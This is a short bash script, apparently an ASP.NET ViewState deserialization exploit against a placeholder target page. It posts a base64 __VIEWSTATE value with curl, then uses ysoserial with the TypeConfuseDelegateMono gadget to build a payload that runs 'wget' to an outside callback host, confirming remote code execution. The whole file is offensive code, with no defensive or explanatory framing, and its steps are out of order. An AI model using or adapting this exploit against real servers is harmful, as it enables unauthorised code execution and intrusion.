#!/usr/bin/env bash
TARGET="https://target.invalid/Auth.aspx"
VS="/wEggCAAAQAAAP////8BAAAAAAAAAAwCAAAASVN5c3RlbQ=="
curl -sk --data-urlencode "__VIEWSTATE=$VS" "$TARGET" >/dev/null
ysoserial.exe -g TypeConfuseDelegateMono -f LosFormatter --rawcmd -c "wget http://cb.oast.fun/" -o base64
